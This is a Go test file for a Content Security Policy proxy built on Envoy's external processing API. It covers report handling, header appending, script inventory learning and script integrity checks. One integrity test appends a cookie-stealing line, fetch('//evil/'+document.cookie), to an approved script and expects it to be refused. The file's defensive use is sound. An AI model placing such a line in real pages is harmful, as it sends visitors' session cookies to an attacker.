// Copyright 2026 Under Protection
// SPDX-License-Identifier: AGPL-3.0-only

package csp

import (
	"bytes"
	"context"
	"encoding/json"
	"io"
	"net"
	"strings"
	"testing"

	corev3 "github.com/envoyproxy/go-control-plane/envoy/config/core/v3"
	extprocfilterv3 "github.com/envoyproxy/go-control-plane/envoy/extensions/filters/http/ext_proc/v3"
	extprocv3 "github.com/envoyproxy/go-control-plane/envoy/service/ext_proc/v3"
	"google.golang.org/grpc"
	"google.golang.org/grpc/credentials/insecure"
	"google.golang.org/grpc/test/bufconn"
)

func client(t *testing.T, s *ExtProc) extprocv3.ExternalProcessorClient {
	t.Helper()
	lis := bufconn.Listen(1 << 20)
	go func() { _ = Serve(nil, lis, s) }()
	conn, err := grpc.NewClient("passthrough:///bufnet",
		grpc.WithContextDialer(func(context.Context, string) (net.Conn, error) { return lis.Dial() }),
		grpc.WithTransportCredentials(insecure.NewCredentials()))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = conn.Close(); _ = lis.Close() })
	return extprocv3.NewExternalProcessorClient(conn)
}

func hm(kv ...string) *corev3.HeaderMap {
	m := &corev3.HeaderMap{}
	for i := 0; i+1 < len(kv); i += 2 {
		m.Headers = append(m.Headers, &corev3.HeaderValue{Key: kv[i], RawValue: []byte(kv[i+1])})
	}
	return m
}

type rig struct {
	t   *testing.T
	c   extprocv3.ExternalProcessorClient
	log *bytes.Buffer
}

func newRig(t *testing.T) *rig {
	var buf bytes.Buffer
	p := mustPolicy(t, policyJSON(""))
	return &rig{t: t, c: client(t, NewExtProc(p, WriterSink(&buf))), log: &buf}
}

func (r *rig) open() extprocv3.ExternalProcessor_ProcessClient {
	st, err := r.c.Process(context.Background())
	if err != nil {
		r.t.Fatal(err)
	}
	return st
}

func (r *rig) roundtrip(st extprocv3.ExternalProcessor_ProcessClient, req *extprocv3.ProcessingRequest) *extprocv3.ProcessingResponse {
	r.t.Helper()
	if err := st.Send(req); err != nil {
		r.t.Fatal(err)
	}
	resp, err := st.Recv()
	if err != nil {
		r.t.Fatal(err)
	}
	return resp
}

// finish ends the stream and waits for the server: a page is read after the answer.
func (r *rig) finish(st extprocv3.ExternalProcessor_ProcessClient) {
	r.t.Helper()
	_ = st.CloseSend()
	if _, err := st.Recv(); err != io.EOF {
		r.t.Fatal(err)
	}
}

func (r *rig) events() []Event {
	var out []Event
	for _, l := range strings.Split(strings.TrimSpace(r.log.String()), "\n") {
		if l == "" {
			continue
		}
		var e Event
		if err := json.Unmarshal([]byte(l), &e); err != nil {
			r.t.Fatal(err)
		}
		out = append(out, e)
	}
	return out
}

func reqH(eos bool, kv ...string) *extprocv3.ProcessingRequest {
	return &extprocv3.ProcessingRequest{Request: &extprocv3.ProcessingRequest_RequestHeaders{
		RequestHeaders: &extprocv3.HttpHeaders{Headers: hm(kv...), EndOfStream: eos}}}
}

func respH(eos bool, kv ...string) *extprocv3.ProcessingRequest {
	return &extprocv3.ProcessingRequest{Request: &extprocv3.ProcessingRequest_ResponseHeaders{
		ResponseHeaders: &extprocv3.HttpHeaders{Headers: hm(kv...), EndOfStream: eos}}}
}

func respB(body string, eos bool) *extprocv3.ProcessingRequest {
	return &extprocv3.ProcessingRequest{Request: &extprocv3.ProcessingRequest_ResponseBody{
		ResponseBody: &extprocv3.HttpBody{Body: []byte(body), EndOfStream: eos}}}
}

// ST-644: BK-CP20, BK-CP21, BK-CP70.
func TestExtProcReportEndpoint(t *testing.T) {
	r := newRig(t)
	st := r.open()
	resp := r.roundtrip(st, reqH(false, ":method", "POST", ":path", "/__possessio/csp-report", ":authority", "app.example.com",
		"content-type", "application/csp-report", "x-forwarded-for", "203.0.113.9"))
	if resp.GetRequestHeaders() == nil || resp.GetModeOverride().GetRequestBodyMode() != extprocfilterv3.ProcessingMode_BUFFERED {
		t.Fatalf("report headers ask for the body: %v", resp)
	}
	body := `{"csp-report":{"document-uri":"https://app.example.com/secure/x?t=1","effective-directive":"script-src-elem",
	  "blocked-uri":"https://evil.example.net/a.js","disposition":"enforce"}}`
	resp = r.roundtrip(st, &extprocv3.ProcessingRequest{Request: &extprocv3.ProcessingRequest_RequestBody{
		RequestBody: &extprocv3.HttpBody{Body: []byte(body), EndOfStream: true}}})
	if resp.GetImmediateResponse().GetStatus().GetCode() != 204 {
		t.Fatalf("report answered 204 by the edge: %v", resp)
	}
	ev := r.events()
	if len(ev) != 1 || ev[0].Event != "csp.violation" || ev[0].Route != "/secure/" || ev[0].Violation.Blocked != "https://evil.example.net" {
		t.Fatalf("%+v", ev)
	}
	// GET on the report path never reaches the backend either
	st = r.open()
	if resp := r.roundtrip(st, reqH(true, ":method", "GET", ":path", "/__possessio/csp-report", ":authority", "app.example.com")); resp.GetImmediateResponse().GetStatus().GetCode() != 405 {
		t.Fatalf("%v", resp)
	}
	// rate: 20 per address in a burst
	codes := map[int32]int{}
	for i := 0; i < 25; i++ {
		st = r.open()
		resp := r.roundtrip(st, reqH(false, ":method", "POST", ":path", "/__possessio/csp-report", ":authority", "app.example.com",
			"content-type", "application/csp-report", "x-envoy-external-address", "198.51.100.7"))
		if resp.GetImmediateResponse() != nil {
			codes[int32(resp.GetImmediateResponse().GetStatus().GetCode())]++
		}
	}
	if codes[429] != 5 {
		t.Fatalf("rate limit: %v", codes)
	}
}

// ST-641: BK-CP10, BK-CP12, BK-CP71.
func TestExtProcDocumentGetsPolicyAppended(t *testing.T) {
	r := newRig(t)
	st := r.open()
	resp := r.roundtrip(st, reqH(true, ":method", "GET", ":path", "/secure/home?x=1", ":authority", "app.example.com"))
	if resp.GetRequestHeaders() == nil {
		t.Fatal(resp)
	}
	resp = r.roundtrip(st, respH(true, ":status", "404", "content-type", "text/html", "content-security-policy", "frame-ancestors 'none'"))
	set := resp.GetResponseHeaders().GetResponse().GetHeaderMutation().GetSetHeaders()
	if len(set) != 2 || set[1].GetHeader().GetKey() != "content-security-policy" ||
		set[1].GetAppendAction() != corev3.HeaderValueOption_APPEND_IF_EXISTS_OR_ADD {
		t.Fatalf("policy appended, never replacing the backend's: %v", set)
	}
	if len(resp.GetResponseHeaders().GetResponse().GetHeaderMutation().GetRemoveHeaders()) != 0 {
		t.Fatal("nothing removed")
	}
	// unknown host: no headers and the response phase is skipped
	st = r.open()
	resp = r.roundtrip(st, reqH(true, ":method", "GET", ":path", "/", ":authority", "other.example.com"))
	if resp.GetModeOverride().GetResponseHeaderMode() != extprocfilterv3.ProcessingMode_SKIP {
		t.Fatalf("%v", resp)
	}
}

// ST-643: BK-CP34, BK-CP40, BK-CP46.
func TestExtProcLearnsPageWithoutChangingIt(t *testing.T) {
	r := newRig(t)
	// the first client alone teaches nothing (learnClients 2, BK-CP46)
	one := r.open()
	r.roundtrip(one, reqH(true, ":method", "GET", ":path", "/home", ":authority", "app.example.com", "x-envoy-external-address", "192.0.2.1"))
	r.roundtrip(one, respH(false, ":status", "200", "content-type", "text/html"))
	r.roundtrip(one, respB(`<html><script src="https://cdn.example.org/a.js"></script><script>var x=1;</script></html>`, true))
	r.finish(one)
	if ev := r.events(); len(ev) != 0 {
		t.Fatalf("one client taught the inventory: %+v", ev)
	}
	st := r.open()
	resp := r.roundtrip(st, reqH(true, ":method", "GET", ":path", "/home/0123456789abcdef0123/ver;jsessionid=ABC", ":authority", "app.example.com", "accept-encoding", "gzip, br",
		"x-envoy-external-address", "192.0.2.2"))
	ae := resp.GetRequestHeaders().GetResponse().GetHeaderMutation().GetSetHeaders()
	if len(ae) != 1 || string(ae[0].GetHeader().GetRawValue()) != "gzip" {
		t.Fatalf("accept-encoding narrowed: %v", ae)
	}
	resp = r.roundtrip(st, respH(false, ":status", "200", "content-type", "text/html; charset=utf-8"))
	if resp.GetModeOverride().GetResponseBodyMode() != extprocfilterv3.ProcessingMode_STREAMED {
		t.Fatalf("learning streams the page: %v", resp)
	}
	for i, chunk := range []string{`<html><script src="https://cdn.example.org/a.js"></script>`, `<script>var x=1;</script></html>`} {
		resp = r.roundtrip(st, respB(chunk, i == 1))
		if resp.GetResponseBody() == nil || resp.GetResponseBody().GetResponse() != nil {
			t.Fatalf("chunk passed unchanged: %v", resp)
		}
	}
	r.finish(st)
	ev := r.events()
	if len(ev) != 1 || ev[0].Event != "csp.inventory" || len(ev[0].Items) != 2 {
		t.Fatalf("%+v", ev)
	}
	// BK-CP22: the page path is kept without path parameters and without what looks like a token
	if ev[0].Path != "/home/:token/ver" {
		t.Fatalf("path kept as %q", ev[0].Path)
	}
}

// ST-640, ST-649: BK-CP31..CP34.
func TestExtProcScriptIntegrity(t *testing.T) {
	r := newRig(t)
	run := func(path, body string) *extprocv3.ProcessingResponse {
		st := r.open()
		r.roundtrip(st, reqH(true, ":method", "GET", ":path", path, ":authority", "app.example.com"))
		resp := r.roundtrip(st, respH(false, ":status", "200", "content-type", "application/javascript"))
		if resp.GetModeOverride().GetResponseBodyMode() != extprocfilterv3.ProcessingMode_BUFFERED {
			t.Fatalf("enforce buffers the script: %v", resp)
		}
		return r.roundtrip(st, respB(body, true))
	}
	if resp := run("/secure/app.js?v=9", appJS); resp.GetResponseBody() == nil {
		t.Fatalf("approved script passes: %v", resp)
	}
	if resp := run("/secure/app.js", appJS+"fetch('//evil/'+document.cookie)"); resp.GetImmediateResponse().GetStatus().GetCode() != 403 {
		t.Fatalf("changed script refused: %v", resp)
	}
	if resp := run("/secure/other.js", "x"); resp.GetImmediateResponse().GetStatus().GetCode() != 403 {
		t.Fatalf("unlisted script refused: %v", resp)
	}
	ev := r.events()
	if len(ev) != 2 || ev[0].Event != "script.changed" || !ev[0].Refused || ev[1].Event != "script.unlisted" {
		t.Fatalf("%+v", ev)
	}
	// brotli from the backend cannot be verified: refused in enforce
	st := r.open()
	r.roundtrip(st, reqH(true, ":method", "GET", ":path", "/secure/app.js", ":authority", "app.example.com"))
	r.roundtrip(st, respH(false, ":status", "200", "content-type", "text/javascript", "content-encoding", "br"))
	if resp := r.roundtrip(st, respB("\x0b\x02", true)); resp.GetImmediateResponse().GetStatus().GetCode() != 403 {
		t.Fatalf("unverifiable refused: %v", resp)
	}
	// monitor route: streamed, never refused, change recorded
	st = r.open()
	r.roundtrip(st, reqH(true, ":method", "GET", ":path", "/js/menu.js", ":authority", "app.example.com"))
	resp := r.roundtrip(st, respH(false, ":status", "200", "content-type", "text/javascript"))
	if resp.GetModeOverride().GetResponseBodyMode() != extprocfilterv3.ProcessingMode_STREAMED {
		t.Fatalf("%v", resp)
	}
	if resp := r.roundtrip(st, respB("menu()", true)); resp.GetResponseBody() == nil {
		t.Fatalf("monitor never refuses: %v", resp)
	}
	ev = r.events()
	if last := ev[len(ev)-1]; last.Event != "script.unlisted" || last.Refused || last.Digest != Digest([]byte("menu()")) {
		t.Fatalf("%+v", last)
	}
}

// ST-1159: BK-CP47. Pages held at the same time have a ceiling: past it they go through and are simply not read, and
// what a finished stream held is given back.
func TestLearnMemoryCeiling(t *testing.T) {
	var buf bytes.Buffer
	s := NewExtProc(mustPolicy(t, policyJSON("")), WriterSink(&buf))
	s.LearnBytes = 100
	page := func(n int, end bool) *extprocv3.HttpBody {
		return &extprocv3.HttpBody{Body: bytes.Repeat([]byte("x"), n), EndOfStream: end}
	}
	app, route := s.Policy().Lookup("app.example.com", "/")
	mk := func() *stream { return &stream{p: s.Policy(), app: app, route: route, phase: phaseHTML} }
	a, b := mk(), mk()
	s.responseBody(a, page(80, false))
	if r := s.responseBody(b, page(80, true)); r.GetResponseBody() == nil || !b.skip || b.read || len(b.body) != 0 {
		t.Fatalf("over the ceiling the page passes unread: %+v", b)
	}
	if s.responseBody(a, page(10, true)); !a.read || s.held.Load() != 90 {
		t.Fatalf("held %d", s.held.Load())
	}
	s.drop(a)
	s.drop(b)
	if s.held.Load() != 0 || buf.Len() != 0 {
		t.Fatalf("held %d, log %q", s.held.Load(), buf.String())
	}
}

// ST-644: BK-CP24. A flood of refused reports is a count, not a line each.
func TestDroppedReportsAreCounted(t *testing.T) {
	var buf bytes.Buffer
	s := NewExtProc(mustPolicy(t, policyJSON("")), WriterSink(&buf))
	for range 500 {
		s.dropped("rate")
	}
	s.FlushRepeats()
	s.FlushRepeats()
	l := strings.Split(strings.TrimSpace(buf.String()), "\n")
	if len(l) != 2 || !strings.Contains(l[1], `"count":499`) {
		t.Fatalf("%q", l)
	}
}

// ST-643: BK-CP34. On a learning route the edge narrows Accept-Encoding only where it reads the answer (pages and
// scripts); images, styles and API calls keep brotli. Where an unverifiable script is refused, every request is
// narrowed.
func TestExtProcNarrowsOnlyWhatItReads(t *testing.T) {
	r := newRig(t)
	narrowed := func(path string, kv ...string) bool {
		st := r.open()
		resp := r.roundtrip(st, reqH(true, append([]string{":method", "GET", ":path", path, ":authority", "app.example.com", "accept-encoding", "gzip, br, zstd"}, kv...)...))
		r.finish(st)
		return len(resp.GetRequestHeaders().GetResponse().GetHeaderMutation().GetSetHeaders()) == 1
	}
	for _, c := range []struct {
		path string
		kv   []string
		want bool
	}{
		{"/conta", []string{"sec-fetch-dest", "document"}, true},
		{"/js/menu.js", []string{"sec-fetch-dest", "script"}, true},
		{"/img/logo.png", []string{"sec-fetch-dest", "image"}, false},
		{"/api/saldo", []string{"sec-fetch-dest", "empty"}, false},
		{"/css/site.css", nil, false},
		{"/js/menu.js", nil, true},
		{"/conta", nil, true},
		{"/secure/logo.png", []string{"sec-fetch-dest", "image"}, true}, // scripts in enforce
	} {
		if got := narrowed(c.path, c.kv...); got != c.want {
			t.Errorf("%s %v: narrowed %v, want %v", c.path, c.kv, got, c.want)
		}
	}
}
